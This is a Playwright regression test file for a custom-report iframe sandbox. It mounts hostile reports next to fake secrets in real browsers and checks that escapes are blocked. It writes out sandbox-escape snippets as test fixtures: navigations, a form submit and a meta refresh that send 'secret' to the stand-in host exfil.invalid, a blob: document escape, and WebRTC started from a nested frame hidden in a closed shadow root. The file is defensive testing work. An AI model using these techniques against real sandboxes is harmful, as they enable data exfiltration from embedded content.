/**
 * Regression test for the custom-report sandbox (spec/045): the production host code
 * (`src/report-sdk/host`) mounts hostile reports in a page holding fake secrets, inside the report
 * frame page served by the production handler (`server/report-frame.js`), in real browsers. jsdom
 * enforces neither iframe sandboxing, CSP nor `Connection-Allowlist`, so unit tests can't check this.
 *
 * Independent checks: each report says what it managed to do (posted to the harness), every request
 * the browser makes is recorded here, and WebRTC packets are counted by local UDP/TCP listeners, so a
 * leak is caught even if a report misreports. The control tests weaken the sandbox on purpose and
 * expect escapes, so a blind test can't pass.
 *
 * Reports only run where `Connection-Allowlist` is enforced (Chromium 152+); Firefox and WebKit must
 * refuse them. Run: npm run test:sandbox (Chromium, Firefox, WebKit) — CI runs Chromium.
 */
import { test as base, expect, type Page } from '@playwright/test';
import { createSocket } from 'dgram';
import { readFileSync } from 'fs';
import { createServer, type AddressInfo } from 'net';
import { execFileSync } from 'child_process';
import { SECRETS } from './secrets';

const HARNESS = 'http://localhost:4473';
const FRAME_PAGES = ['http://127.0.0.1:4473/report-frame', 'http://127.0.0.1:4473/report-frame-unprotected'];
const ATTACK_SUITE = readFileSync(new URL('./reports/attack.html', import.meta.url), 'utf8');

type AttackResult = { name: string; blocked: boolean; detail: string };
type TestMessage = { __sandboxTest: string; [key: string]: unknown };
type HarnessWindow = Window & {
  __harness: {
    mount(html: string): void;
    mountWorker(html: string): void;
    mountWithoutFramePage(html: string): void;
    mountUnprotected(html: string): void;
    sendIssues(issues: unknown[]): void;
    messages(): TestMessage[];
    errors(): string[];
  };
};

const carriesSecret = (text: string) => Object.values(SECRETS).some((secret) => text.includes(secret));

/** Counts packets sent to a STUN server (UDP) and a TURN server (TCP) that never answer. */
type RtcListener = { stun: string; turn: string; packets: () => number };

const test = base.extend<{ leaks: string[]; rtc: RtcListener }>({
  /**
   * Every request that isn't the harness loading itself or the report frame page. Requests from a
   * report (or a worker it started) count whatever their destination: a report needs no network at
   * all. Leaked requests get an empty 200, so nothing leaves the machine and, in control runs, the
   * leak "succeeds".
   */
  leaks: async ({ context, page }, use) => {
    const leaks: string[] = [];
    await context.route('**/*', (route) => {
      const request = route.request();
      let frame;
      try {
        frame = request.frame();
      } catch {
        // Worker and service-worker requests have no frame.
      }
      const url = request.url();
      const fromHarness = frame === page.mainFrame() && url.startsWith(HARNESS);
      const framePage =
        request.isNavigationRequest() && frame?.parentFrame() === page.mainFrame() && FRAME_PAGES.includes(url);
      if ((fromHarness || framePage) && !carriesSecret(url + (request.postData() ?? ''))) return route.continue();
      leaks.push(`${request.method()} ${url}${fromHarness ? '' : ' (not from the harness page)'}`);
      return route.fulfill({ status: 200, contentType: 'text/plain', body: '' });
    });
    // Not `routeWebSocket`: it patches the WebSocket constructor inside every frame, report included,
    // so it would record blocked attempts and change the page under test. This fires only for a
    // socket the browser really opens.
    page.on('websocket', (socket) => leaks.push(`WebSocket ${socket.url()}`));
    await use(leaks);
  },
  rtc: async ({}, use) => {
    let packets = 0;
    const udp = createSocket('udp4').on('message', () => packets++);
    await new Promise<void>((resolve) => udp.bind(0, '127.0.0.1', resolve));
    const tcp = createServer((socket) => {
      packets++;
      socket.destroy();
    });
    await new Promise<void>((resolve) => tcp.listen(0, '127.0.0.1', resolve));
    await use({
      stun: `stun:127.0.0.1:${udp.address().port}`,
      turn: `turn:127.0.0.1:${(tcp.address() as AddressInfo).port}?transport=tcp`,
      packets: () => packets,
    });
    udp.close();
    tcp.close();
  },
});

async function openHarness(page: Page, { frame = 'protected' }: { frame?: 'protected' | 'unprotected' } = {}) {
  await page.goto(`${HARNESS}/${frame === 'unprotected' ? '?frame=unprotected' : ''}`);
  await page.waitForFunction(() => 'mount' in ((window as unknown as HarnessWindow).__harness ?? {}));
}

const mount = (page: Page, html: string) =>
  page.evaluate((report) => (window as unknown as HarnessWindow).__harness.mount(report), html);

const mountWorker = (page: Page, html: string) =>
  page.evaluate((report) => (window as unknown as HarnessWindow).__harness.mountWorker(report), html);

/** Builds a worker report with the same script authors use. */
function buildWorkerReport(entry: string): string {
  const out = new URL(`../test-results/worker-reports/${entry.replace(/\W/g, '_')}.html`, import.meta.url).pathname;
  execFileSync('node', ['scripts/custom-reports/build-worker-report.mjs', entry, out], { stdio: 'pipe' });
  return readFileSync(out, 'utf8');
}

const mountWithoutFramePage = (page: Page, html: string) =>
  page.evaluate((report) => (window as unknown as HarnessWindow).__harness.mountWithoutFramePage(report), html);

const mountUnprotected = (page: Page, html: string) =>
  page.evaluate((report) => (window as unknown as HarnessWindow).__harness.mountUnprotected(report), html);

const sendIssues = (page: Page, issues: unknown[]) =>
  page.evaluate((list) => (window as unknown as HarnessWindow).__harness.sendIssues(list), issues);

const messages = (page: Page, kind: string) =>
  page.evaluate(
    (wanted) => (window as unknown as HarnessWindow).__harness.messages().filter((m) => m.__sandboxTest === wanted),
    kind,
  );

const errors = (page: Page) => page.evaluate(() => (window as unknown as HarnessWindow).__harness.errors());

/** Polls (not `waitForFunction`, which a report CSP would block) until the attack suite reports. */
async function attackResults(page: Page): Promise<AttackResult[]> {
  await expect.poll(async () => (await messages(page, 'attack-results')).length, { timeout: 30_000 }).toBe(1);
  const [message] = await messages(page, 'attack-results');
  return message.results as AttackResult[];
}

const notBlocked = (results: AttackResult[]) =>
  results.filter((result) => !result.blocked).map((result) => `${result.name}: ${result.detail}`);

// A report that tries to leave its frame. If it gets anywhere that runs script, that document posts
// `escaped` — with fresh globals, which is what makes a blob: document dangerous (WebRTC is back).
const ESCAPED_DOCUMENT = `<script>top.postMessage({ __sandboxTest: 'escaped', rtc: typeof RTCPeerConnection }, '*')</script>`;
const navigatingReport = (navigate: string) =>
  `<script>
    top.postMessage({ __sandboxTest: 'started' }, '*');
    const ESCAPED = ${JSON.stringify(ESCAPED_DOCUMENT).replace(/</g, '\\u003c')};
    setTimeout(() => { ${navigate} }, 50);
  </script>`;

const NAVIGATIONS: Record<string, string> = {
  'an https URL': `location.href = 'https://exfil.invalid/nav?d=secret';`,
  'a blob: document': `location.href = URL.createObjectURL(new Blob([ESCAPED], { type: 'text/html' }));`,
  'a data: document': `location.href = 'data:text/html,' + encodeURIComponent(ESCAPED);`,
  'a form submission': `
    const form = Object.assign(document.createElement('form'), { action: 'https://exfil.invalid/form', method: 'get' });
    form.append(Object.assign(document.createElement('input'), { name: 'd', value: 'secret' }));
    document.body.append(form);
    form.submit();`,
  'a meta refresh': `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv="refresh" content="0;url=https://exfil.invalid/refresh">');`,
};

/** Mounts a navigating report and waits long enough for any escape to have happened. */
async function attemptNavigation(page: Page, navigate: string, mountWith = mount) {
  await mountWith(page, navigatingReport(navigate));
  await expect.poll(async () => (await messages(page, 'started')).length).toBe(1);
  await page.waitForTimeout(1500);
}

/**
 * WebRTC from a fresh realm the prelude can't see: the prelude strips nested frames as they're added,
 * but not one inside a closed shadow root. Only `Connection-Allowlist` stops this.
 */
const webRtcReport = ({ stun, turn }: RtcListener) => `<body><script>
  const child = document.createElement('iframe');
  child.srcdoc = ${JSON.stringify(
    `<script>(async () => {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: '${stun}' }, { urls: '${turn}', username: 'SECRET', credential: 'x' }] });
    pc.createDataChannel('x');
    await pc.setLocalDescription(await pc.createOffer());
    top.postMessage({ __sandboxTest: 'rtc-started' }, '*');
  })()</script>`,
  ).replace(/</g, '\\u003c')};
  const host = document.createElement('div');
  host.attachShadow({ mode: 'closed' }).append(child);
  document.body.append(host);
</script>`;

/** Runs the WebRTC report and waits for its peer connection to have had time to send. */
async function attemptWebRtc(page: Page, rtc: RtcListener, mountWith: (page: Page, html: string) => Promise<void>) {
  await mountWith(page, webRtcReport(rtc));
  await expect.poll(async () => (await messages(page, 'rtc-started')).length).toBe(1);
  await page.waitForTimeout(3000);
}

test.describe('custom report sandbox', () => {
  test.skip(({ browserName }) => browserName !== 'chromium', 'Reports only run where Connection-Allowlist is enforced');

  test('delivers the issues to the report, and again when they change', async ({ page, leaks }) => {
    await openHarness(page);
    await mount(
      page,
      `<script>
        addEventListener('message', (event) => {
          if (event.source === parent && event.data?.type === 'issues') {
            top.postMessage({ __sandboxTest: 'received', data: event.data }, '*');
          }
        });
      </script>`,
    );

    await sendIssues(page, [{ key: 'A-1' }]);
    await expect
      .poll(() => messages(page, 'received'))
      .toEqual([{ __sandboxTest: 'received', data: { type: 'issues', bridge: '1', issues: [{ key: 'A-1' }] } }]);

    await sendIssues(page, [{ key: 'A-2' }]);
    await expect
      .poll(async () => (await messages(page, 'received')).at(-1)?.data)
      .toEqual({
        type: 'issues',
        bridge: '1',
        issues: [{ key: 'A-2' }],
      });
    expect(await errors(page)).toEqual([]);
    expect(leaks).toEqual([]);
  });

  test('blocks every attack in the suite', async ({ page, leaks }) => {
    await openHarness(page);
    await mount(page, ATTACK_SUITE);

    const results = await attackResults(page);

    expect(results.length).toBeGreaterThan(25);
    expect(notBlocked(results)).toEqual([]);
    expect(leaks).toEqual([]);
    expect(carriesSecret(JSON.stringify(await messages(page, 'attack-results')))).toBe(false);
  });

  test('sends no WebRTC traffic, even from a nested frame the prelude missed', async ({ page, leaks, rtc }) => {
    await openHarness(page);

    await attemptWebRtc(page, rtc, mount);

    expect(rtc.packets()).toBe(0);
    expect(leaks).toEqual([]);
  });

  for (const [target, navigate] of Object.entries(NAVIGATIONS)) {
    test(`stops a report navigating its frame to ${target}`, async ({ page, leaks }) => {
      await openHarness(page);

      await attemptNavigation(page, navigate);

      expect(await messages(page, 'escaped')).toEqual([]);
      expect(leaks).toEqual([]);
    });
  }

  test('refuses a frame page served without Connection-Allowlist', async ({ page }) => {
    await openHarness(page, { frame: 'unprotected' });

    await mount(page, `<script>top.postMessage({ __sandboxTest: 'started' }, '*')</script>`);

    await expect.poll(() => errors(page)).toEqual([expect.stringMatching(/Chrome or Edge/)]);
    expect(await messages(page, 'started')).toEqual([]);
  });
});

test.describe('browsers without Connection-Allowlist', () => {
  test.skip(({ browserName }) => browserName === 'chromium', 'Chromium enforces it');

  test('refuse to run the report', async ({ page }) => {
    await openHarness(page);

    await mount(page, `<script>top.postMessage({ __sandboxTest: 'started' }, '*')</script>`);

    await expect.poll(() => errors(page)).toEqual([expect.stringMatching(/Chrome or Edge/)]);
    expect(await messages(page, 'started')).toEqual([]);
  });
});

// The same attacks with protections removed: these must find escapes, or the tests above prove nothing.
test.describe('control: a weakened sandbox is caught', () => {
  test.skip(({ browserName }) => browserName !== 'chromium', 'Checks the Chromium-only tests above');

  test('an unprotected frame fails the attack suite and leaks requests', async ({ page, leaks }) => {
    await openHarness(page);
    await mountUnprotected(page, ATTACK_SUITE);

    const escapes = notBlocked(await attackResults(page)).map((line) => line.split(':')[0]);

    expect(escapes).toEqual(
      expect.arrayContaining([
        'origin is opaque',
        'top.localStorage (app token)',
        'WebRTC APIs removed',
        'fetch external',
      ]),
    );
    expect(leaks).toEqual(expect.arrayContaining([expect.stringContaining('https://exfil.invalid/')]));
  });

  test('without the frame page, a nested frame in a shadow root sends WebRTC traffic', async ({ page, rtc }) => {
    await openHarness(page);

    await attemptWebRtc(page, rtc, mountWithoutFramePage);

    expect(rtc.packets()).toBeGreaterThan(0);
  });

  test('without any frame policy, a report escapes to a blob: document with WebRTC back', async ({ page }) => {
    await openHarness(page);

    await attemptNavigation(page, NAVIGATIONS['a blob: document'], mountUnprotected);

    expect(await messages(page, 'escaped')).toEqual([{ __sandboxTest: 'escaped', rtc: 'function' }]);
  });
});

test.describe('worker reports (remote-dom-worker)', () => {
  test.skip(({ browserName }) => browserName !== 'chromium', 'Reports only run where Connection-Allowlist is enforced');

  const ISSUES = [
    { key: 'A-1', fields: { Summary: 'First', Status: { name: 'Done', statusCategory: { key: 'done' } } } },
    {
      key: 'A-2',
      fields: { Summary: 'Second', Status: { name: 'In Progress', statusCategory: { key: 'indeterminate' } } },
    },
    { key: 'A-3', fields: { Summary: 'Third', Status: { name: 'To Do', statusCategory: { key: 'new' } } } },
  ];

  test('draws the report in the page as Atlaskit, with events and issue updates', async ({ page, leaks }) => {
    const html = buildWorkerReport('spec/045-vibe-coded-reports/examples/worker-report/Report.tsx');
    await openHarness(page);
    await mountWorker(page, html);
    await sendIssues(page, ISSUES);

    // In the app page itself, not in a frame.
    const rows = page.locator('#worker-report tbody tr');
    await expect(rows).toHaveCount(3, { timeout: 15_000 });
    await expect(page.locator('#worker-report')).toContainText('3 issue(s)');

    await page.getByRole('button', { name: 'Hide done' }).click();
    await expect(rows).toHaveCount(2);
    await expect(page.getByRole('button', { name: 'Show done' })).toBeVisible();

    await sendIssues(page, ISSUES.slice(1));
    await expect(page.locator('#worker-report')).toContainText('2 issue(s)');

    expect(await errors(page)).toEqual([]);
    expect(leaks).toEqual([]);
  });

  test('drops hostile output and gives the worker no network', async ({ page, leaks }) => {
    const html = buildWorkerReport('playwright/sandbox/reports/hostile-worker.tsx');
    await openHarness(page);
    await mountWorker(page, html);

    // Only what the report drew: the hidden report frame page is next to it, in the same container.
    const report = page.locator('#worker-report [data-report-output]');
    await expect(report).toContainText('hostile report rendered', { timeout: 15_000 });
    await page.waitForTimeout(2000);

    await expect(report.locator('img, a, iframe, style, svg, image')).toHaveCount(0);
    expect(await report.locator('[title="bad-bg"]').evaluate((el) => getComputedStyle(el).backgroundImage)).toBe(
      'none',
    );
    expect(await report.locator('[title="bad-fixed"]').evaluate((el) => getComputedStyle(el).position)).not.toBe(
      'fixed',
    );
    expect(await report.locator('[title="bad-handler"]').evaluate((el) => el.getAttribute('onmouseover'))).toBeNull();
    expect(leaks).toEqual([]);
  });
});
